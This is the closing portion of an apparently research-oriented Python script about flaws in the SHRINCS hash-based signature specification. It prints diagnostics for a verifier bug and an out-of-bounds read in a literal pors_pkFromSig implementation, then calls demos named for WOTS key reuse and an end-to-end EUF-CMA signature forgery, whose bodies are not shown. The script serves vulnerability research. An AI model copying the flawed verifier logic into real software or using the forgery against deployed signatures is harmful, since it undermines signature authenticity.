    print(f"  Buggy Octopus |A_bug|= {v_bug['A_bug_len']}  (breaks at H = {v_bug['break_h']}, drops {v_bug['dropped_nodes']})")
    print(f"  Hypertree position   = tree_idx={v_bug['tree_idx']}, leaf_idx={v_bug['leaf_idx']}")
    print(f"  Internal node(23, 0) = {v_bug['root_node']}  (hashed directly into PORS_PK instead of node(24,0)!)")
    print(f"  Recovered pors_pk    = {v_bug['pors_pk']}")
    print(f"  Buggy verifier       = valid={v_bug['valid']}  (expected_root={v_bug['expected_root']} == pk_root={v_bug['pk_root']})")
    print(f"  Buggy final offset   = {v_bug['final_offset']} == PORS_SIGN_LEN ({SHRINCS_L.PORS_SIGN_LEN})")

    # Literal 9-pors.tex pors_pkFromSig (no break) on bounded PORS_SIGN_LEN slice -> OOB!
    try:
        verify_stateless_vector(
            SHRINCS_L, SHRINCS_L_VEC0_MSG, SHRINCS_L_VEC0_PK, SHRINCS_L_VEC0_SIG,
            early_break_pk=False, allow_flat_overrun=False
        )
        raise AssertionError("Expected OOB error on bounded pors_sig slice!")
    except IndexError as exc:
        print(f"  Literal 9-pors.tex (bounded pors_sig slice): CRASH/OOB -> {exc}")

    # Literal 9-pors.tex pors_pkFromSig on flat buffer (C/C++ pointer semantics) -> reads XMSS layer-0 r[0..16]!
    v_over = verify_stateless_vector(
        SHRINCS_L, SHRINCS_L_VEC0_MSG, SHRINCS_L_VEC0_PK, SHRINCS_L_VEC0_SIG,
        early_break_pk=False, allow_flat_overrun=True
    )
    xmss0_r_prefix = SHRINCS_L_VEC0_SIG[SHRINCS_L.N + SHRINCS_L.PORS_SIGN_LEN : SHRINCS_L.N + SHRINCS_L.PORS_SIGN_LEN + 16]
    print(f"  Literal 9-pors.tex (flat buffer overrun):    final_offset={v_over['final_offset']} (+16B past PORS_SIGN_LEN={SHRINCS_L.PORS_SIGN_LEN})")
    print(f"    Overrun 16 bytes read from XMSS layer-0 r[0..16] = {xmss0_r_prefix.hex()}")
    print(f"    Computed bogus pors_pk = {v_over['pors_pk']}, valid={v_over['valid']} ({v_over.get('reason', 'root mismatch')})")

    # --- Part C ---
    demo_full_shrincs_b_wots_reuse()
    demo_e2e_scaled_euf_cma_forgery()
    print("\nALL CHECKS PASSED.")


if __name__ == "__main__":
    main()
